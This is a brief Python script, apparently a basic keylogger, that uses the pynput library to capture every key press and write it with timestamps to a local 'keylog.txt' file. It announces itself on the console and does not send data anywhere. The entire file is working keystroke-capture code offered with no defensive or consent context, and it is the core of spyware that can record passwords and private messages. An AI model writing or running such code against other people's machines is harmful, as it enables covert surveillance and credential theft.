from pynput import keyboard
import logging

# Set up logging to file
# We will log the keys to 'keylog.txt' in the same directory
logging.basicConfig(filename=("keylog.txt"), level=logging.DEBUG, format='%(asctime)s: %(message)s')

def on_press(key):
    """
    Callback function that is called when a key is pressed.
    """
    try:
        # Log the alphanumeric key pressed
        logging.info(str(key))
        print(f"Key captured: {key}")
    except Exception as e:
        # Handle special keys or errors
        print(f"Error logging key: {e}")

def on_release(key):
    """
    Callback function that is called when a key is released.
    """
    pass

# Set up the listener
# The listener monitors keyboard events
print("Keylogger started. Keystrokes are being captured to 'keylog.txt'.")
print("Close the terminal window to stop the logger.")

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
